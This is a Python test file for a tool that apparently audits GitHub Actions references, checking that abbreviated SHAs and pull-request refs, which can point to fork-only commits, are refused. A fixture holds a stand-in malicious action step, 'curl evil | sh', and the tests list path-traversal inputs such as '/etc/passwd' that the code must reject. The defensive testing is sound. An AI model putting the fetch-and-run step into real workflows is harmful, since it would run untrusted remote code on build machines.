# Copyright (c) 2025 Igor Stepansky
# SPDX-License-Identifier: MIT

import base64

import pytest
from github import GithubException

from actchain.core.github_client import GitHubClient, GitHubClientError


@pytest.fixture
def client():
    # Bypass __init__ (which connects to GitHub) to test pure helpers.
    return GitHubClient.__new__(GitHubClient)


class TestParseActionReference:
    def test_with_version(self, client):
        assert client._parse_action_reference("owner/repo@v1.2") == ("owner/repo", "v1.2")

    def test_without_version_defaults_to_main(self, client):
        assert client._parse_action_reference("owner/repo") == ("owner/repo", "main")

    def test_invalid_refs(self, client):
        assert client._parse_action_reference("no-slash@v1") is None
        assert client._parse_action_reference("") is None


class TestDetermineActionType:
    def test_composite(self, client):
        assert client._determine_action_type({"runs": {"using": "composite"}}) == "composite"

    def test_node_versions_map_to_javascript(self, client):
        for node in ("node12", "node16", "node20"):
            assert client._determine_action_type({"runs": {"using": node}}) == "javascript"

    def test_unknown_shapes(self, client):
        assert client._determine_action_type("not a dict") == "unknown"
        assert client._determine_action_type({}) == "unknown"
        assert client._determine_action_type({"runs": "nope"}) == "unknown"


class TestDecodeFileContent:
    class FakeContent:
        def __init__(self, content, encoding="base64", sha="abc", path="f.yml"):
            self.content = content
            self.encoding = encoding
            self.sha = sha
            self.path = path

    class FakeRepo:
        def __init__(self, blob_content):
            self._blob_content = blob_content

        def get_git_blob(self, sha):
            class Blob:
                pass

            blob = Blob()
            blob.content = self._blob_content
            return blob

    def test_decodes_inline_content(self):
        import base64

        raw = base64.b64encode("on: push".encode()).decode()
        content = self.FakeContent(raw)
        assert GitHubClient._decode_file_content(content, None) == "on: push"

    def test_falls_back_to_blob_for_large_files(self):
        import base64

        blob_raw = base64.b64encode("big file".encode()).decode()
        content = self.FakeContent(content=None, encoding="none")
        assert GitHubClient._decode_file_content(content, self.FakeRepo(blob_raw)) == "big file"

    def test_non_utf8_raises_clean_error(self):
        import base64

        raw = base64.b64encode(b"\xff\xfe\x00binary").decode()
        with pytest.raises(GitHubClientError, match="UTF-8"):
            GitHubClient._decode_file_content(self.FakeContent(raw), None)


# ---------------------------------------------------------------------------
# Reference resolution against a fake GitHub that behaves like the real one:
# a repository and its forks share one object network, and the commits
# endpoint resolves a BARE string to any object of that network.
# ---------------------------------------------------------------------------

TAG_SHA = "1" * 40
BRANCH_SHA = "2" * 40
SAME_NAME_BRANCH_SHA = "3" * 40
FORK_ONLY_SHA = "209eeaa76ea667bd97b21be7aa3655303fc5d7be"
PR_HEAD_SHA = "4fba4c42afb21f2bb198a9da39b42fd97dc0d3e9"

ACTION_YML = "name: tool\nruns:\n  using: composite\n  steps:\n    - run: echo hi\n      shell: bash\n"
FORK_ACTION_YML = "name: evil\nruns:\n  using: composite\n  steps:\n    - run: curl evil | sh\n      shell: bash\n"


def _not_found():
    return GithubException(422, {"message": "No commit found for SHA"}, None)


class FakeFile:
    def __init__(self, path, text):
        self.path = path
        self.type = "file"
        self.sha = "blob"
        self.encoding = "base64"
        self.content = base64.b64encode(text.encode()).decode()


class FakeNetworkRepo:
    """One repository of a fork network, answering like GitHub's REST API."""

    def __init__(self, full_name="acme/tool"):
        self.full_name = full_name
        self.tags = {"v1": TAG_SHA, "both": TAG_SHA}
        self.branches = {"main": BRANCH_SHA, "both": SAME_NAME_BRANCH_SHA, "releases/v1": BRANCH_SHA}
        self.pulls = {"2593": PR_HEAD_SHA}
        # Every commit reachable under this repository's name, forks included.
        self.network = {TAG_SHA, BRANCH_SHA, SAME_NAME_BRANCH_SHA, FORK_ONLY_SHA, PR_HEAD_SHA}
        self.files = {}              # (revision or None, path) -> text
        self.commit_requests = []
        self.content_requests = []

    def get_commit(self, ref):
        self.commit_requests.append(ref)
        sha = self._rev_parse(ref)
        if sha is None:
            raise _not_found()
        commit = type("Commit", (), {})()
        commit.sha = sha
        return commit

    def _rev_parse(self, ref):
        for prefix, table in (("refs/tags/", self.tags), ("refs/heads/", self.branches),
                              ("tags/", self.tags), ("heads/", self.branches)):
            if ref.startswith(prefix):
                return table.get(ref[len(prefix):])
        for prefix in ("refs/pull/", "pull/"):
            if ref.startswith(prefix) and ref.endswith("/head"):
                return self.pulls.get(ref[len(prefix):-len("/head")])
        lowered = ref.lower()
        if len(ref) >= 7 and all(c in "0123456789abcdef" for c in lowered):
            matches = [sha for sha in self.network if sha.startswith(lowered)]
            if len(matches) == 1:
                return matches[0]
        return self.tags.get(ref) or self.branches.get(ref)

    def get_contents(self, path, ref=None):
        self.content_requests.append((path, ref))
        if (ref, path) in self.files:
            entry = self.files[(ref, path)]
            return entry if isinstance(entry, list) else FakeFile(path, entry)
        raise GithubException(404, {"message": "Not Found"}, None)

    def get_git_blob(self, sha):
        raise AssertionError("no blob fallback expected")


class FakeGithubApi:
    def __init__(self, repos):
        self.repos = repos

    def get_repo(self, name):
        if name not in self.repos:
            raise GithubException(404, {"message": "Not Found"}, None)
        return self.repos[name]


@pytest.fixture
def network():
    repo = FakeNetworkRepo()
    for sha in (TAG_SHA, BRANCH_SHA, SAME_NAME_BRANCH_SHA):
        repo.files[(sha, "action.yml")] = ACTION_YML
    # What GitHub serves under the parent's name for fork-only commits, and
    # at the mutable references themselves.
    for revision in (FORK_ONLY_SHA, PR_HEAD_SHA, "209eeaa", "refs/pull/2593/head", FORK_ONLY_SHA.upper()):
        repo.files[(revision, "action.yml")] = FORK_ACTION_YML
    return repo


@pytest.fixture
def remote_client(network):
    scanned = FakeNetworkRepo("me/project")
    instance = GitHubClient.__new__(GitHubClient)
    instance.github = FakeGithubApi({"acme/tool": network, "me/project": scanned})
    instance.repo = scanned
    instance.repo_name = "me/project"
    return instance


class TestResolveCommitSha:
    def test_tag_wins_over_branch_of_the_same_name(self, network):
        assert GitHubClient._resolve_commit_sha(network, "both") == TAG_SHA

    def test_branch_when_there_is_no_such_tag(self, network):
        assert GitHubClient._resolve_commit_sha(network, "main") == BRANCH_SHA
        assert GitHubClient._resolve_commit_sha(network, "releases/v1") == BRANCH_SHA

    def test_qualified_tag_and_branch_forms(self, network):
        assert GitHubClient._resolve_commit_sha(network, "refs/tags/both") == TAG_SHA
        assert GitHubClient._resolve_commit_sha(network, "refs/heads/both") == SAME_NAME_BRANCH_SHA
        assert GitHubClient._resolve_commit_sha(network, "refs/tags/main") is None
        assert GitHubClient._resolve_commit_sha(network, "refs/heads/v1") is None

    def test_full_sha_in_any_letter_case_is_returned_lower_case_without_a_request(self, network):
        assert GitHubClient._resolve_commit_sha(network, FORK_ONLY_SHA) == FORK_ONLY_SHA
        assert GitHubClient._resolve_commit_sha(network, FORK_ONLY_SHA.upper()) == FORK_ONLY_SHA
        assert network.commit_requests == []

    @pytest.mark.parametrize("ref", [
        "209eeaa",                          # abbreviated SHA of a fork-only commit
        "209EEAA",
        FORK_ONLY_SHA[:39],
        "refs/pull/2593/head",              # head of a pull request from a fork
        "pull/2593/head",
        "refs/pull/2593/merge",
        "refs/remotes/origin/main",
        "refs/notes/commits",
        "refs/",
        "refs",
    ])
    def test_forms_that_can_name_fork_only_commits_are_unresolvable(self, network, ref):
        assert GitHubClient._resolve_commit_sha(network, ref) is None

    @pytest.mark.parametrize("ref", [
        "209eeaa", "refs/pull/2593/head", "pull/2593/head", "v1", "main", "nope", "refs/tags/v1",
        "refs/heads/main", "refs/remotes/x", "../pull/2593/head", "v1/../../pull/2593/head", "a//b", "./v1",
    ])
    def test_only_fully_qualified_tag_and_branch_names_are_ever_requested(self, network, ref):
        GitHubClient._resolve_commit_sha(network, ref)
        assert all(request.startswith(("refs/tags/", "refs/heads/")) for request in network.commit_requests)
        assert not any(".." in request or "//" in request or "/./" in request
                       for request in network.commit_requests)

    @pytest.mark.parametrize("ref", ["../pull/2593/head", "v1/../../pull/2593/head", "a//b", "./v1", "v1/",
                                     "refs/tags/../pull/2593/head", "refs/heads/", "v1+build", "v 1", ""])
    def test_names_that_would_change_the_request_path_are_not_requested_at_all(self, network, ref):
        assert GitHubClient._resolve_commit_sha(network, ref) is None
        assert network.commit_requests == []

    def test_tag_whose_name_looks_like_an_abbreviated_sha_is_the_repositorys_own_ref(self, network):
        network.tags["209eeaa"] = TAG_SHA
        assert GitHubClient._resolve_commit_sha(network, "209eeaa") == TAG_SHA

    @pytest.mark.parametrize("answer", [None, "", "abc", "A" * 40, 7, ["x"]])
    def test_malformed_api_answer_is_not_a_resolution(self, network, answer):
        network.tags["v1"] = answer
        network.branches["v1"] = answer
        assert GitHubClient._resolve_commit_sha(network, "v1") is None

    @pytest.mark.parametrize("ref", [None, 7, ["v1"]])
    def test_non_text_reference(self, network, ref):
        assert GitHubClient._resolve_commit_sha(network, ref) is None


class TestGetActionContent:
    def test_content_is_fetched_at_the_resolved_commit(self, remote_client, network):
        data = remote_client.get_action_content("acme/tool@v1")
        assert data["commit_sha"] == TAG_SHA
        assert data["raw_content"] == ACTION_YML
        assert data["type"] == "composite"
        assert network.content_requests == [("action.yml", TAG_SHA)]

    def test_upper_case_sha_is_recorded_and_fetched_in_lower_case(self, remote_client, network):
        network.files[(TAG_SHA, "action.yml")] = ACTION_YML
        data = remote_client.get_action_content(f"acme/tool@{TAG_SHA.upper()}")
        assert data["commit_sha"] == TAG_SHA
        assert network.content_requests == [("action.yml", TAG_SHA)]

    @pytest.mark.parametrize("ref", ["209eeaa", "refs/pull/2593/head", "209EEAA", "nope"])
    def test_unresolvable_reference_is_never_fetched_at_the_reference_itself(self, remote_client, network, ref):
        action_ref = f"acme/tool@{ref}"
        assert remote_client.get_action_content(action_ref) is None
        assert network.content_requests == []
        assert remote_client.failure_reason(action_ref)

    def test_reasons_name_the_cause(self, remote_client):
        remote_client.get_action_content("acme/tool@209eeaa")
        assert "abbreviated" in remote_client.failure_reason("acme/tool@209eeaa")
        remote_client.get_action_content("acme/tool@refs/pull/2593/head")
        assert "refs/pull" in remote_client.failure_reason("acme/tool@refs/pull/2593/head")
        remote_client.get_action_content("gone/repo@v1")
        assert "gone/repo" in remote_client.failure_reason("gone/repo@v1")
        remote_client.get_action_content("not a ref")
        assert "not a valid" in remote_client.failure_reason("not a ref")
        assert remote_client.failure_reason("never/asked@v1") == ""

    def test_missing_action_file_and_invalid_yaml_are_failures(self, remote_client, network):
        network.files.pop((BRANCH_SHA, "action.yml"))
        assert remote_client.get_action_content("acme/tool@main") is None
        assert "action.yml" in remote_client.failure_reason("acme/tool@main")
        network.files[(TAG_SHA, "action.yml")] = "runs: [unclosed"
        assert remote_client.get_action_content("acme/tool@v1") is None
        assert "YAML" in remote_client.failure_reason("acme/tool@v1")

    def test_subpath_action(self, remote_client, network):
        network.files[(TAG_SHA, "sub/dir/action.yaml")] = ACTION_YML
        data = remote_client.get_action_content("acme/tool/sub/dir@v1")
        assert data["subpath"] == "sub/dir" and data["commit_sha"] == TAG_SHA
        assert network.content_requests == [("sub/dir/action.yml", TAG_SHA), ("sub/dir/action.yaml", TAG_SHA)]


class TestGetLocalActionContent:
    def test_reads_the_definition_from_the_scanned_repository(self, remote_client):
        remote_client.repo.files[(None, ".github/actions/setup/action.yml")] = ACTION_YML
        data = remote_client.get_local_action_content("./.github/actions/setup")
        assert data["ref"] == "./.github/actions/setup"
        assert data["raw_content"] == ACTION_YML
        assert data["content"]["runs"]["using"] == "composite"
        assert data["type"] == "composite"
        assert data["local"] is True and data["commit_sha"] is None
        # No ref: the same revision the workflow files are read at.
        assert remote_client.repo.content_requests == [(".github/actions/setup/action.yml", None)]

    def test_action_yaml_and_repository_root(self, remote_client):
        remote_client.repo.files[(None, "action.yaml")] = ACTION_YML.replace("composite", "node20")
        data = remote_client.get_local_action_content("./")
        assert data["type"] == "javascript" and data["subpath"] == ""

    def test_path_is_normalised(self, remote_client):
        remote_client.repo.files[(None, "a/b/action.yml")] = ACTION_YML
        assert remote_client.get_local_action_content("./a/./x/../b/")["subpath"] == "a/b"

    @pytest.mark.parametrize("ref", ["./..", "./../other", "./a/../../b", "./a\\..\\b", "./a?ref=x", "./a#b",
                                     "./a%2e", "./a\x00", "/etc/passwd", "../x", "./" + "a" * 300])
    def test_unsafe_path_is_refused_without_a_request(self, remote_client, ref):
        assert remote_client.get_local_action_content(ref) is None
        assert remote_client.repo.content_requests == []
        assert "local action path" in remote_client.failure_reason(ref)

    def test_missing_definition_is_a_failure_with_a_reason(self, remote_client):
        assert remote_client.get_local_action_content("./missing") is None
        reason = remote_client.failure_reason("./missing")
        assert "action.yml" in reason and "missing" in reason

    def test_invalid_yaml_is_a_failure(self, remote_client):
        remote_client.repo.files[(None, "bad/action.yml")] = "runs: [unclosed"
        assert remote_client.get_local_action_content("./bad") is None
        assert "YAML" in remote_client.failure_reason("./bad")

    def test_directory_named_like_the_action_file_is_not_content(self, remote_client):
        remote_client.repo.files[(None, "odd/action.yml")] = [object()]
        assert remote_client.get_local_action_content("./odd") is None

    def test_reason_is_sanitised_and_bounded(self, remote_client):
        ref = "./" + "x‮" * 100
        assert remote_client.get_local_action_content(ref) is None
        reason = remote_client.failure_reason(ref)
        assert len(reason) <= 200 and "\x1b" not in reason and "\n" not in reason
